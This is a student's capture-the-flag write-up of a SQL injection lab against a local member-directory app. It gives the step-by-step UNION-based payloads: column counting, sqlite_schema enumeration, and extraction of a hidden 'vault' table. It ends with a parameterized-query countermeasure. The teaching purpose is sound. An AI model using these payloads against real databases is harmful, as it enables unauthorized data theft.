Write-up User Enum
=============================

Organisational 
--------------


**Name**: `Luca Artinian`  
**Student ID**: `2052772`  
**Exercise**: `05_user_enum`

Do we have permission to share and discuss (an anonymized version of) your write-up? (Yes/No)  
**Permission granted**: `Yes`


Write-up
--------

### 1. Flag

**Flag**: `SPRITZ{union_select_all_the_secrets}`


### 2. Vulnerability

**Name**: `SQL Injection (SQLi)`

**Description**: The application allows attackers to manipulate the *SQL query* used when searching the member directory by supplying specially constructed input through the name lookup input. This allows attackers to alter the behavior of the *SQL query* and retrieve data from the table that the member directory does not normally display.  

**How did you identify it?**: The challenge states:

```text
A member directory lets you search members by name. The most interesting data lives in a table the page never shows you.

_Hint_: This one is difficult. You probaly need to read up on SQL injections.
```

Navigating to the address `http://127.0.0.1:8105/` displays a **Member directory** and prompts users to search members by name.  
Inspecting the *Network* tab, I found a *GET* request displaying *Server: Werkzeug/3.1.9 Python/3.11.18*, so the directory seems to be running on *Python* in the backend.

Inspecting the source code with *CTRL+U* displayed the following in the `<body>`of the HTML:

```html
<form method="get">
    <input name="q" value="" placeholder="alice">
    <button type="submit">Search</button>
  </form>
```

As a first test, I used the placeholder value `alice`. The search redirected me to `http://127.0.0.1:8105/?q=alice` and displayed a table with two columns, showing `alice` under **Username**, and `alice Loves hiking and photography.` as her **Bio**.  
I then tested single-character inputs, such as `a`, `b`, `c`, etc. These showed me two other usernames, `bob` and `carol`, and the search query seems to be based on partial matching. For example, using `b` only showed `bob`, while using `c` showed both `alice` and `carol` since both usernames contain it.

I then tested various special character combinations to try and purposely cause errors, to better understand the underlying mechanism.  
When using `'` as input, I got the following error: *SQL error: unrecognized token: "'"*.  
Using `''` as input shows *No members matched.*, while using `' '` as input shows the error *SQL error: near "'%'": syntax error*.  
Seeing this, I used `%` as input. This revealed all three usernames at once:

```text
Username  Bio
alice     Loves hiking and photography.
bob       Coffee enthusiast.
carol     Reads too many books.
```

Interestingly, using a blank input query ` ` as well as using the comment initiator `' --` also showed the same table as above.

Seeing this, I theorized the query in the backend as being something like:

```sql
SELECT username, bio FROM members
WHERE username LIKE '%INPUT%';
```


### 3. Weakness

**Description**: The application appears to take the user-controlled input stored in the variable `q` and then use it to construct an *SQL query* through string concatenation. Since the input is directly incorporated into the SQL statement, special characters such as `'` or `--` allow attackers to alter the query's syntax and behavior.  


### 4. Exploit

**Name**: SQL Injection: Database Enumeration & Data Extraction

**Description**: Following the challenge advice, I looked up more online about *SQL Injection*, since it seems to be the likely exploit here.  
I found [this](https://portswigger.net/web-security/sql-injection/union-attacks) article to be very useful and learned of two ways of determining the number of columns.

To find the number of columns returned by the SQL query, I first tested using `' ORDER BY X--` as input, starting with `X` as 1 and then incrementing by 1.  
Using `X` with a value of 3 showed the error: *SQL error: 1st ORDER BY term out of range - should be between 1 and 2*.

I then used a similar approach by using `' UNION SELECT null--` as input, and when I used `' UNION SELECT null,null,null--` I got the error: *SQL error: SELECTs to the left and right of UNION do not have the same number of result columns*. 

Both tests indicate that there are 2 columns, and in particular, when using `' UNION SELECT null,null--` as input, it showed the table as:

```text
Username  Bio
None      None
alice     Loves hiking and photography.
bob       Coffee enthusiast.
carol     Reads too many books.
```

I then tried replacing each `null` with string values, using `' UNION SELECT 'test','test'--`, which displayed the text `test`, proving that the rows are capable of displaying text. Putting all of this together, I assumed the most likely exploit to be a **UNION-based SQL Injection**.

To go any further, I had to first find the names used by the table and columns. To find the table name, I used random guesses using the format `' UNION SELECT null,null FROM <...>--`, but most resulted in the error: *SQL error: no such table: <...>*. The only one that worked was `members`, which only confirmed the existence of a table named `members`.

After more research online, I noticed how all the errors I was getting aligned well with *SQLite*, so I assumed it was being used in the backend. I also found online that *SQLite* has a special table-like schema called `sqlite_schema`, containing various information on the SQL objects being used. Knowing this, I used `' UNION SELECT name, type FROM sqlite_schema--` as input. This gave me some more information, showing the table now as:

```text
Username  Bio
None      None
alice     Loves hiking and photography.
bob       Coffee enthusiast.
carol     Reads too many books.
members   table
vault     table
```

This confirmed the existence of the `members` table but also gave me the name of another table `vault`. After seeing this approach worked, I slightly modified the `sqlite_schema` input by trying to figure out more about the two tables.

Using `' UNION SELECT sql,type FROM sqlite_schema WHERE type="table" AND name="members"--` as input displayed the result in the table as in the first row below.  
Similarly, using `' UNION SELECT sql,type FROM sqlite_schema WHERE type="table" AND name="vault"--` as input displayed the result in the table as in the second row below:

```text
Username  Bio
CREATE TABLE members (username TEXT, bio TEXT)  table
CREATE TABLE vault (secret TEXT)                table
```

This confirmed that the `members` table used column names `username` and `bio`, and that the table `vault` contained a single column named `secret`. Since the **UNION-based Injection** exploit worked so far, and the `secret` column is able to display text, I used `' UNION SELECT vault.secret,null FROM vault--` as input to display its contents. This successfully revealed the flag. 

**How does it work? (Cause/Effect)**: By providing specially constructed input, I was able to alter the behavior of the SQL query performed in the backend.  
By using, `'` I closed the SQL string literal, allowing me to introduce the additional query `UNION SELECT` and also *filter out* any unwanted SQL syntax by using the comment initiator `--`.  

After seeing that *SQLite* was likely being used, taking advantage of the table `sqlite_schema` allowed me to recover the table names and column names, as well as the hidden `vault.secret`.  

The final successful input `' UNION SELECT vault.secret,null FROM vault--` uses all of the above to display the text within `vault.secret`, where the second `null` value was needed in order for the `UNION` operation to work correctly. Any unwanted SQL is then filtered by using `--` at the end.


### 5. Countermeasures

**Name and briefly describe one Countermeasure**: A potential countermeasure could be having the application separate the user-supplied input from the actual SQL structure. As seen in the slides, use prepared statements with bound parameters. For example:

```py
q = """
SELECT username, bio FROM members
WHERE username LIKE ?
"""

cursor.execute(q, ("%" + user_input + "%",))
```

This way, the SQL query is defined separately, where `?` acts as a placeholder. The user input is then treated as a value, and the surrounding `%` preserve the original partial matching logic of the query.

**How would it affect your exploit?**: The user-controlled input would be treated entirely as a literal search term, even if it contained special SQL characters such as `'` or `--`. This would prevent my injection from altering the SQL query, since the additional SQL instructions would no longer alter the query.


### 6. Comments

-/-






